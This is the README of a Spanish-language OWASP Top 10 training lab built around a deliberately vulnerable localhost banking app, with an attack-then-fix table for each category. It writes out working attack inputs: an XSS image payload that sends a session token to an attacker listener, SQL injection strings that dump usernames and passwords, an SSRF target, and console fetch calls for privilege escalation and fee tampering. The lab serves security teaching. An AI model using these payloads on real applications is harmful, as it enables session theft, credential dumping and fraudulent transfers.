# Laboratorio: Mi banca

`vulnerable/` tiene al menos una falla por cada categoría de OWASP Top 10: 2025. Solo escucha en localhost: no la publiques ni la uses como base de un proyecto.

Necesitas Node 22.13 o superior y Chrome. La base de datos es SQLite en memoria: al reiniciar vuelve a su estado inicial.

```bash
cd vulnerable
npm ci
npm start                      # http://localhost:5400
```

En otras terminales, desde `laboratorio/`:

```bash
node verificar.mjs vulnerable  # empieza en 0 de 22
node atacante/servidor.js      # página atacante en :5402 y servicio interno en :5403
```

Usuarios: `ana` (C-100), `luis` (C-200) y `admin` (C-900). Clave: `demo`. Después de cada cambio, detén y repite `npm start`. Si reinicias, vuelve a ingresar.

## Primero ataca, después corrige

| | Ataque | Corrección |
| --- | --- | --- |
| **A01** | Entra como ana y abre `/?cuenta=C-200`. En Importar logo escribe `http://127.0.0.1:5403/` | Compara la cuenta y el rol con la sesión. Lista exacta de orígenes para el logo |
| **A02** | En las herramientas de Chrome, abre Sources y busca `App.jsx` | Cabeceras de seguridad, sin CORS y sin sourcemaps |
| **A03** | `npm audit` | Quita lodash. Crea `.npmrc` con `min-release-age=3` |
| **A04** | Busca `llave-privada` en `dist/`. Compara los hashes que obtienes en A05 | `scrypt` con sal. La llave no va en el navegador |
| **A05** | Dos ataques, abajo | Pinta el detalle como texto. Consulta con parámetros |
| **A06** | Repite una transferencia desde la consola con `comision: -500` | El servidor calcula la comisión y valida el monto |
| **A07** | Ingresa con un usuario inventado y luego con luis y otra clave. Compara los mensajes | Un solo mensaje, límite de intentos, cookie `HttpOnly` y salida en el servidor |
| **A08** | Desde la consola, `PUT /api/perfil` con `rol: 'admin'` | Toma solo `nombre` |
| **A09** | Mira la terminal del servidor mientras alguien ingresa | Escribe los eventos en `seguridad.log`, sin claves |
| **A10** | Transfiere desde la consola sin `destino` y revisa el saldo. Bloquea `/api/perfil` en la pestaña Network y recarga | Valida antes, usa una transacción y un manejador de errores. `rol === 'admin'` |

**A05, XSS.** Entra como luis y transfiere 1 a `C-100` con este detalle. Después entra como ana en una ventana de incógnito y mira la terminal del atacante:

```html
<img src=x onerror="new Image().src='http://127.0.0.1:5402/robo?d='+localStorage.token">
```

**A05, SQL.** En Buscar, como ana:

```
' OR 1=1 --
' UNION SELECT 1, usuario, clave, 0 FROM usuarios --
```

**Para los ataques desde la consola**, pega esto primero:

```js
const enviar = (ruta, method, cuerpo) => fetch('/api' + ruta, {
  method,
  headers: { 'Content-Type': 'application/json', Authorization: 'Bearer ' + localStorage.token },
  body: JSON.stringify(cuerpo),
}).then((r) => r.text()).then(console.log)

enviar('/transferencias', 'POST', { origen: 'C-100', destino: 'C-200', monto: 1, comision: -500 })  // A06
enviar('/perfil', 'PUT', { nombre: 'Ana', rol: 'admin' })                                          // A08
enviar('/transferencias', 'POST', { origen: 'C-100', monto: 100, comision: 1 })                    // A10
```

## CSRF

Al principio no funciona, porque el token no viaja solo. Cuando pases la sesión a una cookie (A07), empieza a importar: rechaza las solicitudes de otro sitio.

## Límites del verificador

`verificar.mjs` hace solicitudes reales a tu app y también busca indicios en el código. Llegar a 22 no demuestra que la app sea segura. Busca al menos una falla que no revise.

La solución está en `solucion/`. Usa el mismo puerto: detén la tuya antes de levantarla.
